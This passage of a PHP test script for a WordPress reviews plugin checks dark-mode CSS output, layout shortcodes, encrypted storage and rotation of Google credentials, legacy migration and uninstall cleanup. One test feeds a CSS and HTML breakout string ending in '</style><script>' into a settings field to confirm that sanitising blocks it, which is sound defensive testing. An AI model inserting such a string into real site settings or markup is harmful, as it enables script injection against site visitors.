		update_option( 'wholefeed_options', array_merge( $saved, array( 'dark_card_bg_color' => '#102030', 'dark_meta_color' => '#c0c0c0' ) ) );
		$dyn = wholefeed_build_dynamic_css();
		ifr_check( false !== strpos( $dyn, '.if-reviews-wrap.if-scheme-dark{--if-card-bg-color:#102030;' ) && false !== strpos( $dyn, '--if-meta-color:#c0c0c0;' ), 'dark colours in the generated CSS for the Dark scheme' );
		ifr_check( (bool) preg_match( '/@media \(prefers-color-scheme: dark\)\{\.if-reviews-wrap\.if-scheme-auto\{--if-card-bg-color:#102030;/', $dyn ), 'dark colours used by the device scheme on dark devices' );
		update_option( 'wholefeed_options', $saved );

		/* Dark star and accent colours, layout options (2.9.0). */
		$clean = wholefeed_sanitize_options( array( 'dark_accent_color' => '#123456', 'dark_star_color' => 'x', 'summary_position' => 'diagonal', 'card_align' => 'center', 'avatar_shape' => 'square', 'theme_dark_selector' => '.dark}body{color:red} </style><script>', 'show_date' => '1' ) );
		ifr_check( '#123456' === $clean['dark_accent_color'] && '' === $clean['dark_star_color'], 'dark accent kept, bad dark star blanked' );
		ifr_check( 'top' === $clean['summary_position'] && 'center' === $clean['card_align'] && 'square' === $clean['avatar_shape'], 'layout options sanitised' );
		ifr_check( false === strpbrk( $clean['theme_dark_selector'], '{}<>;/' ), 'dark mode selector cannot break out of the stylesheet' );
		ifr_check( 1 === $clean['show_date'] && 0 === $clean['show_source_badge'], 'date and source switches saved' );

		$saved = get_option( 'wholefeed_options' );
		update_option( 'wholefeed_options', array_merge( $saved, array( 'dark_accent_color' => '#123456', 'dark_star_color' => '#abcdef' ) ) );
		$dyn = wholefeed_build_dynamic_css();
		ifr_check( (bool) preg_match( '/\.if-reviews-wrap\.if-scheme-dark\{[^}]*--if-accent-color:#123456;[^}]*--if-star-color:#abcdef;/', $dyn ), 'dark accent and star in the Dark scheme CSS' );
		ifr_check( false !== strpos( $dyn, ':is([data-color-mode*="dark"], [data-theme="dark"], .dark-mode, .is-dark-theme, .dark) .if-reviews-wrap.if-scheme-theme{--if-accent-color:#123456;' ), 'dark accent follows the theme\'s dark mode with Match my theme' );
		update_option( 'wholefeed_options', array_merge( $saved, array( 'dark_accent_color' => '#123456', 'theme_dark_selector' => '' ) ) );
		ifr_check( false !== strpos( wholefeed_build_dynamic_css(), '@media (prefers-color-scheme: dark){.if-reviews-wrap.if-scheme-theme{--if-accent-color:#123456;' ), 'no dark mode selector: follow the device' );
		update_option( 'wholefeed_options', $saved );
		ifr_check( false === strpos( wholefeed_build_dynamic_css(), 'if-scheme-theme{' ), 'no theme dark rule when no dark accent or star is set' );

		$html = do_shortcode( '[wholefeed_reviews limit="2" summary="left" summary_align="center" card_align="end"]' );
		ifr_check( false !== strpos( $html, 'if-has-side-summary' ) && false !== strpos( $html, 'if-summary-left' ) && strpos( $html, 'if-reviews-header' ) < strpos( $html, 'class="if-reviews-main"' ), 'summary beside the reviews' );
		ifr_check( false !== strpos( $html, 'if-summary-align-center' ) && false !== strpos( $html, 'if-align-end' ), 'alignment attributes become classes' );
		$html = do_shortcode( '[wholefeed_reviews limit="2" summary="bottom"]' );
		ifr_check( strpos( $html, 'class="if-cards"' ) < strpos( $html, 'if-reviews-header' ) && false === strpos( $html, 'if-reviews-main' ), 'summary below the reviews' );
		$html = do_shortcode( '[wholefeed_reviews limit="2" summary="right" show_header="no"]' );
		ifr_check( false === strpos( $html, 'if-has-side-summary' ) && false === strpos( $html, 'if-reviews-header' ), 'no side column without a summary' );
		$block = wholefeed_render_block( array( 'limit' => 2, 'summaryPosition' => 'right', 'cardAlign' => 'center' ) );
		ifr_check( false !== strpos( $block, 'if-summary-right' ) && false !== strpos( $block, 'if-align-center' ), 'Reviews block layout options become classes' );

		update_option( 'wholefeed_options', array_merge( $saved, array( 'avatar_shape' => 'none', 'show_date' => 0, 'show_source_badge' => 0 ) ) );
		$html = do_shortcode( '[wholefeed_reviews limit="2"]' );
		ifr_check( false === strpos( $html, 'class="if-avatar ' ) && false === strpos( $html, 'if-review-date' ), 'avatars, dates and sources can be turned off' );
		update_option( 'wholefeed_options', $saved );

		/* Featured review style options (2.8.0). */
		$featured_id = array_values( wp_list_filter( wholefeed_get_reviews(), array( 'display' => true ) ) )[0]['id'];
		$one = do_shortcode( '[wholefeed_review id="' . $featured_id . '" scheme="dark" card_style="minimal" density="compact"]' );
		ifr_check( false !== strpos( $one, 'if-scheme-dark' ) && false !== strpos( $one, 'if-card-minimal' ) && false !== strpos( $one, 'if-density-compact' ), 'featured shortcode style attributes become classes' );
		$one = wholefeed_render_featured_block( array( 'reviewId' => $featured_id, 'scheme' => 'auto', 'cardStyle' => 'outlined' ) );
		ifr_check( false !== strpos( $one, 'if-scheme-auto' ) && false !== strpos( $one, 'if-card-outlined' ) && false !== strpos( $one, 'if-featured' ), 'Featured Review block style options become classes' );
		$one = wholefeed_render_featured_block( array( 'reviewId' => $featured_id, 'cardAlign' => 'center' ) );
		ifr_check( false !== strpos( $one, 'if-align-center' ), 'Featured Review block alignment' );

		/* Match my theme: the default for new sites, kept off for updated ones. */
		ifr_check( 'theme' === wholefeed_default_options()['color_scheme'], 'new sites default to Match my theme' );
		ifr_check( in_array( 'if-scheme-theme', wholefeed_style_classes( array_merge( wholefeed_get_options(), array( 'color_scheme' => 'theme' ) ) ), true ), 'theme scheme gets its class' );
		$keep = get_option( 'wholefeed_options' );
		$old  = $keep;
		unset( $old['color_scheme'] );
		update_option( 'wholefeed_options', $old );
		update_option( 'wholefeed_version', '2.5.0' );
		wholefeed_upgrade();
		ifr_check( 'light' === get_option( 'wholefeed_options' )['color_scheme'], 'updated site with saved settings keeps the light look' );
		delete_option( 'wholefeed_options' );
		update_option( 'wholefeed_version', '2.4.0' );
		wholefeed_upgrade();
		ifr_check( 'light' === get_option( 'wholefeed_options' )['color_scheme'], 'updated site on default settings keeps the light look' );
		update_option( 'wholefeed_options', $keep );
		update_option( 'wholefeed_version', WHOLEFEED_VERSION );
		ifr_check( 0 === count( array_diff( array( '#dfd08d' ), array( '#dfd08d' ) ) ) && is_array( wholefeed_theme_palette() ), 'theme palette reader returns a list' );

		/* "Imported from Google" only when switched on, and only on synced reviews. */
		$synced = array_values( array_filter( wholefeed_get_reviews(), function ( $r ) { return ! empty( $r['synced'] ); } ) );
		$typed  = array_values( array_filter( wholefeed_get_reviews(), function ( $r ) { return empty( $r['synced'] ); } ) );
		$label  = function ( $review, $on ) {
			ob_start();
			wholefeed_render_card( $review, array_merge( wholefeed_get_options(), array( 'show_import_label' => $on ) ) );
			return false !== strpos( ob_get_clean(), 'Imported from Google' );
		};
		ifr_check( ! empty( $synced ) && $label( $synced[0], 1 ) && ! $label( $synced[0], 0 ) && ! $label( $typed[0], 1 ), 'import label on synced reviews only, when switched on' );

		/* Settings page preview renders with the real card markup. */
		ob_start();
		wholefeed_render_style_preview();
		$preview = ob_get_clean();
		ifr_check( false !== strpos( $preview, 'id="if-reviews-preview"' ) && 2 === substr_count( $preview, '<article class="if-review-card' ) && false !== strpos( $preview, 'id="if-reviews-preset"' ), 'settings preview and presets render' );
		update_option( 'wholefeed_options', $saved );

		/* Revoke sends the token in the body. */
		wholefeed_google_revoke( 'rt-xyz' );
		$seen = get_option( 'ifr_test_revoked' );
		ifr_check( false === strpos( $seen['url'], 'rt-xyz' ) && 'rt-xyz' === $seen['body']['token'], 'revoke token in body' );

		/* Block editor: Authors only see reviews already shown on the site. */
		$hidden = ifr_review( 'Hidden Harriet', 2, 'Private', '2026-03-03', 'direct' );
		update_post_meta( $hidden, '_wholefeed_display_on_website', '0' );
		$editor_list = function ( $user ) {
			wp_set_current_user( $user );
			return wp_json_encode( wholefeed_picker_list() );
		};
		$as_author = $editor_list( $users['author'] );
		$as_editor = $editor_list( $users['editor'] );
		wp_set_current_user( 1 );
		ifr_check( false !== strpos( $as_author, 'Li Wei' ) && false === strpos( $as_author, 'Hidden Harriet' ), 'author editor data has shown reviews only' );
		ifr_check( false !== strpos( $as_editor, 'Hidden Harriet' ), 'editor editor data includes hidden reviews' );

		/* Updates: only from release zips. */
		ifr_check( array( 'latest_release' => 1 ) === wholefeed_release_only_strategies( array( 'latest_release' => 1, 'latest_tag' => 2, 'branch' => 3 ) ), 'update strategies limited to releases' );
		ifr_check( false !== has_filter( 'puc_vcs_update_detection_strategies-if-reviews', 'wholefeed_release_only_strategies' ), 'release-only filter registered' );

		/* Revoke result is reported. */
		ifr_check( true === wholefeed_google_revoke( 'rt-ok' ), 'revoke success reported' );
		$fail = function ( $pre, $args, $url ) { return false !== strpos( $url, '/revoke' ) ? new WP_Error( 'down', 'down' ) : $pre; };
		add_filter( 'pre_http_request', $fail, 20, 3 );
		ifr_check( false === wholefeed_google_revoke( 'rt-fail' ), 'revoke failure reported' );
		remove_filter( 'pre_http_request', $fail, 20 );

		/* Migration runs after an update on any request, once per version. */
		$sealed = ifr_raw();
		update_option( 'wholefeed_google', array( 'client_id' => 'cid.apps.googleusercontent.com', 'client_secret' => 'GOCSPX-old', 'refresh_token' => 'rt-1', 'account' => 'accounts/111', 'location' => 'locations/222', 'location_title' => 'Test Co Melbourne' ), false );
		update_option( 'wholefeed_version', '2.4.2' );
		wholefeed_google_migrate_after_update();
		ifr_check( wholefeed_is_encrypted( ifr_raw()['client_secret'] ) && WHOLEFEED_VERSION === get_option( 'wholefeed_version' ), 'plain values from an older version encrypted after update' );

		/* Saving a setting keeps values that cannot be re-encrypted right now. */
		$before = ifr_raw();
		add_filter( 'wholefeed_crypto_available', '__return_false' );
		wholefeed_google_update( array( 'auto_sync' => 1 ) );
		$after = ifr_raw();
		ifr_check( $before['client_secret'] === $after['client_secret'] && $before['refresh_token'] === $after['refresh_token'], 'unrelated save keeps stored values while encryption is unavailable' );
		remove_filter( 'wholefeed_crypto_available', '__return_false' );
		ifr_check( 'GOCSPX-old' === wholefeed_google_get()['client_secret'], 'values readable again afterwards' );

		/* Fail closed: without encryption nothing private is stored. */
		add_filter( 'wholefeed_crypto_available', '__return_false' );
		ifr_connection();
		$raw = ifr_raw();
		ifr_check( '' === $raw['client_secret'] && '' === $raw['refresh_token'] && '' === $raw['account'], 'nothing private stored when encryption is unavailable' );
		ifr_check( false !== strpos( ifr_page(), 'this server cannot encrypt data' ), 'cannot-encrypt message shown' );
		remove_filter( 'wholefeed_crypto_available', '__return_false' );

		/* Security review hardening (2.9.1). */
		$clean = wholefeed_google_clean_detail( "<b>invalid_client</b>:
  bad " . str_repeat( 'x', 400 ) );
		ifr_check( 0 === strpos( $clean, 'invalid_client: bad x' ) && false === strpos( $clean, '<' ) && 300 === mb_strlen( $clean ), 'Google error text is plain, one line, at most 300 characters' );
		update_option( 'wholefeed_google', array_merge( (array) get_option( 'wholefeed_google', array() ), array( 'client_secret' => 'plain-legacy-secret', 'refresh_token' => 'plain-legacy-token' ) ) );
		add_filter( 'wholefeed_crypto_available', '__return_false' );
		$g = wholefeed_google_get();
		ifr_check( '' === $g['client_secret'] && '' === $g['refresh_token'] && 1 === (int) $g['plain_blocked'], 'old unencrypted credentials are not used while encryption is unavailable' );
		ifr_check( false !== strpos( ifr_page(), 'are not encrypted, so they are not being used' ), 'the page explains why syncing stopped' );
		remove_filter( 'wholefeed_crypto_available', '__return_false' );
		$g = wholefeed_google_get();
		ifr_check( 'plain-legacy-secret' === $g['client_secret'] && ! $g['plain_blocked'], 'readable again once encryption works (so they can be migrated)' );
		wholefeed_google_migrate_encryption();
		ifr_check( wholefeed_is_encrypted( ifr_raw()['client_secret'] ) && 0 === (int) ifr_raw()['plain_blocked'], 'then moved into encrypted storage' );

		/* Leave a connection sealed with the wp-config.php keys for the next phase. */
		ifr_connection();
		break;

	case 'dedicated-key':
		// WHOLEFEED_ENCRYPTION_KEY is now defined: values move to it automatically.
		wholefeed_crypto_used_old_key( false );
		wholefeed_google_migrate_encryption();
		wholefeed_crypto_used_old_key( false );
		$g = wholefeed_google_get();
		ifr_check( 'rt-1' === $g['refresh_token'] && ! $g['key_changed'], 'values readable after adding a dedicated key' );
		ifr_check( ! wholefeed_crypto_used_old_key(), 'values re-encrypted with the dedicated key' );
		break;

	case 'wrong-key':
		// A different dedicated key: nothing can decrypt the values.
		$g = wholefeed_google_get();
		ifr_check( 1 === (int) $g['key_changed'] && '' === $g['refresh_token'], 'unreadable values detected' );
		ifr_check( ! wholefeed_google_is_connected(), 'shows as not connected' );
		ifr_check( false !== strpos( ifr_page(), 'could not be decrypted' ), 'asks for the secret and a reconnect' );
		$before = ifr_raw();
		wholefeed_google_update( array( 'auto_sync' => 1 ) );
		$after = ifr_raw();
		ifr_check( $before['refresh_token'] === $after['refresh_token'] && $before['client_secret'] === $after['client_secret'] && $before['location'] === $after['location'], 'saving a setting does not wipe unreadable values' );
		ifr_check( 0 === (int) $after['key_changed'] && 1 === (int) wholefeed_google_get()['key_changed'], 'key_changed worked out on read, not stored' );
		break;

	case 'key-back':
		// The first dedicated key is back: nothing was lost.
		$g = wholefeed_google_get();
		ifr_check( 'rt-1' === $g['refresh_token'] && 'GOCSPX-test-secret' === $g['client_secret'] && ! $g['key_changed'], 'values readable again when the key returns' );
		ifr_check( wholefeed_google_is_connected(), 'still connected' );
		ifr_check( false !== strpos( ifr_page(), 'shorter than 32 characters' ), 'warns that the dedicated key is short' );

		/* The daily sync comes back after a deactivation removed it. */
		$auto_was = (int) wholefeed_google_get()['auto_sync'];
		wholefeed_google_update( array( 'auto_sync' => 1 ) );
		wholefeed_google_deactivate();
		ifr_check( ! wp_next_scheduled( WHOLEFEED_GOOGLE_CRON ) && has_action( 'admin_init', 'wholefeed_google_restore_schedule' ), 'deactivation removes the daily sync; admin pages check for it' );
		wholefeed_google_restore_schedule();
		ifr_check( (bool) wp_next_scheduled( WHOLEFEED_GOOGLE_CRON ), 'daily sync scheduled again when automatic sync is on' );
		wholefeed_google_update( array( 'auto_sync' => 0 ) );
		wholefeed_google_deactivate();
		wholefeed_google_restore_schedule();
		ifr_check( ! wp_next_scheduled( WHOLEFEED_GOOGLE_CRON ), 'not scheduled when automatic sync is off' );
		wholefeed_google_update( array( 'auto_sync' => $auto_was ) );
		wholefeed_google_schedule( $auto_was );
		break;

	case 'key-rotate':
		// A new, longer dedicated key, with the old one as WHOLEFEED_ENCRYPTION_KEY_PREVIOUS.
		$page = ifr_page(); // Opening the page moves saved values to the new key.
		ifr_check( false === strpos( $page, 'shorter than 32 characters' ) && false === strpos( $page, 'could not be decrypted' ), 'long new key: no warnings' );
		wholefeed_crypto_used_old_key( false );
		$g = wholefeed_google_get();
		ifr_check( 'rt-1' === $g['refresh_token'] && ! wholefeed_crypto_used_old_key(), 'values moved to the new key' );
		break;

	case 'key-rotated':
		// The previous key has been removed: the new key alone reads everything.
		$g = wholefeed_google_get();
		ifr_check( 'rt-1' === $g['refresh_token'] && 'GOCSPX-test-secret' === $g['client_secret'] && ! $g['key_changed'], 'readable with the new key alone after rotating' );
		break;

	case 'constant-credentials':
		wholefeed_google_update( array( 'client_id' => 'typed', 'client_secret' => 'typed', 'refresh_token' => '', 'location' => '', 'account' => '', 'key_changed' => 0 ) );
		$raw = ifr_raw();
		$g   = wholefeed_google_get();
		ifr_check( '' === $raw['client_id'] && '' === $raw['client_secret'], 'wp-config.php credentials not stored' );
		ifr_check( 'CONST-SECRET' === $g['client_secret'], 'wp-config.php credentials used' );
		$page = ifr_page();
		ifr_check( false !== strpos( $page, '(WHOLEFEED_GOOGLE_CLIENT_SECRET)' ) && false === strpos( $page, 'CONST-SECRET' ), 'form says where the secret is set, without showing it' );
		break;

	case 'database-key':
		// run.sh replaced the wp-config.php keys with the sample placeholder.
		ifr_check( 'database' === wholefeed_crypto_key_source() && ! wholefeed_crypto_secure(), 'key in database detected' );
		ifr_connection( array( 'refresh_token' => '', 'location' => '', 'account' => '' ) );
		$page = ifr_page();
		ifr_check( false !== strpos( $page, 'Connecting is turned off until this site has security keys' ), 'blocking message shown' );
		ifr_check( false === strpos( $page, 'value="Connect to Google"' ), 'Connect not offered' );
		ifr_connection( array( 'needs_reconnect' => 1 ) );
		ifr_check( (bool) preg_match( '/value="Reconnect"[^>]*disabled/', ifr_page() ), 'Reconnect disabled' );
		ifr_connection();
		ifr_check( wholefeed_google_is_connected(), 'existing connection kept' );
		update_option( 'ifr_mock_fixture', 2 );
		$result = wholefeed_google_run_sync();
		ifr_check( ! is_wp_error( $result ), 'existing connection keeps syncing' );
		break;

	case 'keys-restored':
		// Keys are back in wp-config.php: values move off the database key.
		wholefeed_crypto_used_old_key( false );
		wholefeed_google_migrate_encryption();
		wholefeed_crypto_used_old_key( false );
		$g = wholefeed_google_get();
		ifr_check( 'rt-1' === $g['refresh_token'] && ! $g['key_changed'], 'values readable after adding keys, no reconnect needed' );
		ifr_check( ! wholefeed_crypto_used_old_key(), 'values re-encrypted off the database key' );
		ifr_check( wholefeed_crypto_secure() && false !== strpos( ifr_page(), 'Connected' ), 'connected, nothing blocked' );
		break;

	case 'legacy-seed':
		// Put the database back the way 3.0.1 leaves it.
		ifr_connection( array( 'auto_sync' => 1, 'skipped' => array() ) );
		$one = ifr_review( 'Legacy Lena', 4, 'Kept through the upgrade.', '2025-05-05', 'google' );
		update_post_meta( $one, '_wholefeed_google_review_id', 'g-legacy' );
		update_post_meta( $one, '_wholefeed_source_label', '' );
		wp_set_object_terms( $one, 'legacy-cat', 'wholefeed_review_category' );
		$two = ifr_review( 'Legacy Hidden', 1, 'Spam', '2025-05-06', 'direct' );
		wholefeed_set_visibility( $two, 'spam' );
		wp_trash_post( ifr_review( 'Legacy Trash', 2, 'Binned', '2025-05-07', 'direct' ) );
		$other = wp_insert_post( array( 'post_type' => 'post', 'post_title' => 'Not a review', 'meta_input' => array( '_if_rating' => 'another plugin' ) ) );
		$opts = wholefeed_get_options();
		$opts['header_title'] = 'Legacy title';
		$opts['min_rating']   = 3; // A 2.x site that never ran 3.0.0.
		update_option( 'wholefeed_options', $opts );
		global $wpdb;
		$expect = array(
			'posts' => (int) $wpdb->get_var( "SELECT COUNT(*) FROM {$wpdb->posts} WHERE post_type = 'wholefeed_review'" ),
			'meta'  => (int) $wpdb->get_var( "SELECT COUNT(*) FROM {$wpdb->postmeta} m JOIN {$wpdb->posts} p ON p.ID = m.post_id WHERE p.post_type = 'wholefeed_review' AND m.meta_key LIKE '\_wholefeed\_%'" ),
			'terms' => (int) $wpdb->get_var( "SELECT COUNT(*) FROM {$wpdb->term_taxonomy} WHERE taxonomy = 'wholefeed_review_category'" ),
			'marked' => (int) $wpdb->get_var( "SELECT COUNT(*) FROM {$wpdb->postmeta} WHERE meta_key = '_wholefeed_hidden_reason' AND meta_value = 'reason_needed'" ),
			'one'   => $one,
			'two'   => $two,
			'other' => $other,
		);
		update_option( 'ifr_legacy_expect', $expect );
		$raw = ifr_raw();
		ifr_check( wholefeed_is_encrypted( $raw['refresh_token'] ), 'legacy: connection sealed' );
		$wpdb->query( "UPDATE {$wpdb->postmeta} m JOIN {$wpdb->posts} p ON p.ID = m.post_id SET m.meta_key = REPLACE( m.meta_key, '_wholefeed_', '_if_' ) WHERE p.post_type = 'wholefeed_review' AND m.meta_key LIKE '\_wholefeed\_%'" );
		$wpdb->query( "UPDATE {$wpdb->posts} SET post_type = 'if_review' WHERE post_type = 'wholefeed_review'" );
		$wpdb->query( "UPDATE {$wpdb->term_taxonomy} SET taxonomy = 'if_review_category' WHERE taxonomy = 'wholefeed_review_category'" );
		$wpdb->query( "DELETE FROM {$wpdb->options} WHERE option_name IN ( 'wholefeed_options', 'wholefeed_google', 'wholefeed_version', 'wholefeed_legacy' ) OR option_name LIKE '\_transient%wholefeed%'" );
		wp_cache_flush();
		update_option( 'if_reviews_options', $opts );
		update_option( 'if_reviews_google', $raw, false );
		update_option( 'if_reviews_version', '2.9.3' );
		wp_schedule_event( time() + 3600, 'daily', 'if_reviews_google_sync_event' );
		remove_all_actions( 'shutdown' );
		break;

	case 'legacy-wait':
		// The earlier version is still active: its data is left alone.
		global $wpdb;
		$expect = get_option( 'ifr_legacy_expect' );
		ifr_check( wholefeed_legacy_pending() && false === get_option( 'wholefeed_legacy' ), 'legacy: waits while the earlier version is active' );
		ifr_check( $expect['posts'] === (int) $wpdb->get_var( "SELECT COUNT(*) FROM {$wpdb->posts} WHERE post_type = 'if_review'" ) && 'Legacy title' === get_option( 'if_reviews_options' )['header_title'], 'legacy: nothing moved meanwhile' );
		wholefeed_get_options();
		ifr_check( false === get_option( 'wholefeed_options' ) && false === get_option( 'wholefeed_version' ), 'legacy: no defaults or version stored over the real ones' );
		break;

	case 'legacy-moved':
		global $wpdb;
		$expect = get_option( 'ifr_legacy_expect' );
		ifr_check( 'yes' === get_option( 'wholefeed_legacy' ) && ! wholefeed_legacy_pending(), 'legacy: data moved on the first load' );
		ifr_check( $expect['posts'] === (int) $wpdb->get_var( "SELECT COUNT(*) FROM {$wpdb->posts} WHERE post_type = 'wholefeed_review'" ) && 0 === (int) $wpdb->get_var( "SELECT COUNT(*) FROM {$wpdb->posts} WHERE post_type = 'if_review'" ), 'legacy: every review moved, trash included (' . $expect['posts'] . ')' );
		$meta = (int) $wpdb->get_var( "SELECT COUNT(*) FROM {$wpdb->postmeta} m JOIN {$wpdb->posts} p ON p.ID = m.post_id WHERE p.post_type = 'wholefeed_review' AND m.meta_key LIKE '\_wholefeed\_%'" );
		$marked = (int) $wpdb->get_var( "SELECT COUNT(*) FROM {$wpdb->postmeta} WHERE meta_key = '_wholefeed_hidden_reason' AND meta_value = 'reason_needed'" ) - $expect['marked'];
		ifr_check( $expect['meta'] + $marked === $meta && 0 === (int) $wpdb->get_var( "SELECT COUNT(*) FROM {$wpdb->postmeta} m JOIN {$wpdb->posts} p ON p.ID = m.post_id WHERE p.post_type = 'wholefeed_review' AND m.meta_key LIKE '\_if\_%'" ), "legacy: every field moved ({$expect['meta']}, plus $marked marked 'reason needed' by the upgrade)" );
		ifr_check( 'another plugin' === get_post_meta( $expect['other'], '_if_rating', true ), 'legacy: other post types\' fields left alone' );
		ifr_check( $expect['terms'] === (int) $wpdb->get_var( "SELECT COUNT(*) FROM {$wpdb->term_taxonomy} WHERE taxonomy = 'wholefeed_review_category'" ) && has_term( 'legacy-cat', 'wholefeed_review_category', $expect['one'] ), 'legacy: categories moved and still assigned' );
		$opts = wholefeed_get_options();
		ifr_check( 'Legacy title' === $opts['header_title'] && false === get_option( 'if_reviews_options' ) && false === get_option( 'if_reviews_google' ) && false === get_option( 'if_reviews_version' ), 'legacy: settings moved, earlier ones removed' );
		ifr_check( WHOLEFEED_VERSION === get_option( 'wholefeed_version' ) && ! isset( get_option( 'wholefeed_options' )['min_rating'] ) && 3 === (int) get_option( 'wholefeed_rating_filter_removed' ), 'legacy: upgrade steps from the earlier version ran' );
		$g = wholefeed_google_get();
		ifr_check( 'rt-1' === $g['refresh_token'] && 'GOCSPX-test-secret' === $g['client_secret'] && ! $g['key_changed'] && wholefeed_google_is_connected(), 'legacy: Google connection readable with IF_REVIEWS_ENCRYPTION_KEY' );
		ifr_check( 'constant' === wholefeed_crypto_key_source(), 'legacy: earlier wp-config.php constant honoured' );
		ifr_check( false !== strpos( wholefeed_google_redirect_uri(), 'action=if_reviews_google_callback' ), 'legacy: Google sign-in address unchanged' );
		wholefeed_legacy_callback(); // On admin_init.
		ifr_check( has_action( 'admin_post_if_reviews_google_callback', 'wholefeed_google_handle_callback' ) && has_action( 'admin_post_nopriv_if_reviews_google_callback', 'auth_redirect' ), 'legacy: sign-in address answered' );
		ifr_check( wp_next_scheduled( WHOLEFEED_GOOGLE_CRON ) && ! wp_next_scheduled( 'if_reviews_google_sync_event' ), 'legacy: daily sync rescheduled' );
		$strip = function ( $html ) {
			return preg_replace( array( '/if-reviews-\d+/', '/"seed":\d+/', '/&quot;seed&quot;:\d+/' ), '', $html );
		};
		$old_html = $strip( do_shortcode( '[if_reviews category="legacy-cat"]' ) );
		ifr_check( false !== strpos( $old_html, 'Legacy Lena' ) && $strip( do_shortcode( '[wholefeed_reviews category="legacy-cat"]' ) ) === $old_html, 'legacy: [if_reviews] renders the same as [wholefeed_reviews]' );
		ifr_check( false !== strpos( do_shortcode( '[if_review id="' . $expect['one'] . '"]' ), 'Legacy Lena' ) && shortcode_exists( 'if_reviews_rating' ) && shortcode_exists( 'if_reviews_buttons' ), 'legacy: other shortcodes work' );
		ifr_check( false !== strpos( do_blocks( '<!-- wp:if-reviews/reviews {"category":"legacy-cat"} /-->' ), 'Legacy Lena' ) && false !== strpos( do_blocks( '<!-- wp:if-reviews/featured {"reviewId":' . $expect['one'] . '} /-->' ), 'Legacy Lena' ) && false !== strpos( do_blocks( '<!-- wp:if-reviews/rating /-->' ), 'if-rating-badge' ), 'legacy: earlier blocks render' );
		ifr_check( false === WP_Block_Type_Registry::get_instance()->get_registered( 'if-reviews/reviews' )->supports['inserter'], 'legacy: earlier blocks not offered for new content' );
		ifr_check( 7 === wholefeed_batch_size(), 'legacy: earlier developer filters still run' );
		$req = new WP_REST_Request( 'GET', '/if-reviews/v1/cards' );
		$res = rest_do_request( $req );
		ifr_check( 200 === $res->get_status() && false !== strpos( $res->get_data()['html'], 'if-review-card' ) && false === strpos( $res->get_data()['html'], 'Legacy Hidden' ), 'legacy: earlier "Show more" address answers, hidden reviews stay private' );
		ifr_check( 'spam' === wholefeed_hidden_reason( $expect['two'] ), 'legacy: moderation reason kept' );
		wholefeed_legacy_migrate();
		ifr_check( 'Legacy title' === wholefeed_get_options()['header_title'], 'legacy: running again changes nothing' );
		ifr_check( ! wholefeed_legacy_lock() ? false : true, 'legacy: lock released after the move' );
		ifr_check( ! wholefeed_legacy_lock(), 'legacy: lock can only be taken once' );
		wholefeed_legacy_unlock();
		break;

	case 'before-uninstall':
		ifr_connection( array( 'refresh_token' => 'rt-uninstall' ) );
		// "Delete all reviews" ticked, with a trashed review and categories around.
		$options                        = get_option( 'wholefeed_options', array() );
		$options['delete_on_uninstall'] = 1;
		update_option( 'wholefeed_options', $options );
		$trashed = ifr_review( 'In The Bin', 3, 'Trashed', '2025-01-01', 'direct' );
		wp_set_object_terms( $trashed, 'binned', 'wholefeed_review_category' );
		wp_trash_post( $trashed );
		ifr_check( (bool) get_option( 'wholefeed_options' )['delete_on_uninstall'], 'delete-on-uninstall ticked' );
		set_transient( 'wholefeed_google_plan_9', array( 1 ), 600 );
		set_transient( 'other_plugin_transient', 1, 600 );
		ifr_check( wholefeed_is_encrypted( ifr_raw()['refresh_token'] ), 'token encrypted before uninstall' );
		break;

	case 'after-uninstall':
		$seen = get_option( 'ifr_test_revoked' );
		ifr_check( isset( $seen['body']['token'] ) && 'rt-uninstall' === $seen['body']['token'], 'uninstall decrypts and revokes the token' );
		ifr_check( false === get_option( 'wholefeed_google' ), 'settings removed' );
		ifr_check( false === get_transient( 'wholefeed_google_plan_9' ) && 1 == get_transient( 'other_plugin_transient' ), 'only the plugin\'s temporary data removed' );
		global $wpdb;
		$left_posts = (int) $wpdb->get_var( "SELECT COUNT(*) FROM {$wpdb->posts} WHERE post_type = 'wholefeed_review'" );
		$left_terms = (int) $wpdb->get_var( "SELECT COUNT(*) FROM {$wpdb->term_taxonomy} WHERE taxonomy = 'wholefeed_review_category'" );
		ifr_check( 0 === $left_posts && 0 === $left_terms, "every review (trash included) and category removed ($left_posts posts, $left_terms terms left)" );
		break;

	default:
		ifr_check( false, "unknown phase '$phase'" );
}

if ( $GLOBALS['ifr_failures'] > 0 ) {
	exit( 1 );
}
